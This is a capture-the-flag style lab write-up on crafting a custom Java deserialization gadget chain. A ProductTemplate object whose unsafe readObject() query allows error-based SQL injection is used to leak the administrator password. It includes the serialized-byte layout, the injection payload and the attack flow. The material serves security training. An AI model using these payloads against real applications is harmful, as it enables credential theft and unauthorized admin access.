# Lab 08 – Developing a Custom Gadget Chain for Java Deserialization

**Difficulty:** Expert  
**Topic:** Insecure Deserialization  
**Goal:** Extract the administrator's password via SQL injection in a custom gadget chain, then log in as administrator

---

## Summary

The application uses Java `ObjectInputStream.readObject()` to deserialize the session cookie. Source code is disclosed at `/backup/`. One of the classes, `ProductTemplate`, has a custom `readObject()` that executes a SQL query using the deserialized `id` field without sanitization — giving SQL injection via deserialization. The PostgreSQL database runs as the `postgres` superuser, enabling error-based data extraction.

---

## Recon: Source Code Disclosure

`/backup/` lists two files:

**`AccessTokenUser.java`** — the normal session object; `readObject()` does nothing dangerous.

**`ProductTemplate.java`** — the gadget:
```java
private void readObject(ObjectInputStream inputStream) throws IOException, ClassNotFoundException {
    inputStream.defaultReadObject();
    // ...
    String sql = String.format("SELECT * FROM products WHERE id = '%s' LIMIT 1", id);
    Statement statement = connect.createStatement();
    ResultSet resultSet = statement.executeQuery(sql);
    // ...
}
```

The `id` field is embedded directly into the SQL string — classic string-formatted SQL injection.

**DB credentials (from source):** `postgres:password` on `localhost:5432/postgres` — the default PostgreSQL superuser.

---

## Building the Custom Gadget Chain

There is no existing ysoserial chain for `ProductTemplate`. The payload must be constructed manually as raw Java serialization bytes.

**Java serialization format for `ProductTemplate`:**

```
ac ed 00 05           magic + version
73                    TC_OBJECT
72                    TC_CLASSDESC
  00 23               class name length (35)
  <class name>        "data.productcatalog.ProductTemplate"
  00 00 00 00 00 00 00 01   serialVersionUID = 1L
  02                  SC_SERIALIZABLE
  00 01               1 field
  4c                  field type 'L' (Object)
  00 02 69 64         field name "id"
  74 00 12            TC_STRING, length 18
  <type desc>         "Ljava/lang/String;"
  78                  TC_ENDBLOCKDATA
  70                  TC_NULL (no superclass)
74                    TC_STRING (value of 'id')
  00 xx <sql bytes>   the injection payload
```

This is constructed in Python using `struct.pack('>H', ...)` for 2-byte big-endian lengths.

---

## Exploitation: Error-Based SQL Injection

Inject into the `id` field:
```sql
' AND 1=CAST((SELECT password FROM users WHERE username='administrator') AS INT)--
```

Resulting SQL:
```sql
SELECT * FROM products WHERE id = '' AND 1=CAST((SELECT password FROM users WHERE username='administrator') AS INT)-- ' LIMIT 1
```

PostgreSQL cannot cast a string password to `INTEGER` and throws:
```
ERROR: invalid input syntax for type integer: "PASSWORD_VALUE_HERE"
```

This `PSQLException` is wrapped in an `IOException` and displayed in the HTTP 500 response body, leaking the administrator's password.

---

## Attack Flow

```
1. Craft ProductTemplate serialization with injected id
2. Base64-encode → set as session cookie
3. GET / → 500 Internal Server Error
4. Parse error: invalid input syntax for type integer: "<PASSWORD>"
5. POST /login with administrator:<password>
6. Lab solved
```

---

## Solve Script

```
python solve.py <LAB_URL>
```

No external tools needed — pure Python constructs the Java serialized bytes manually.
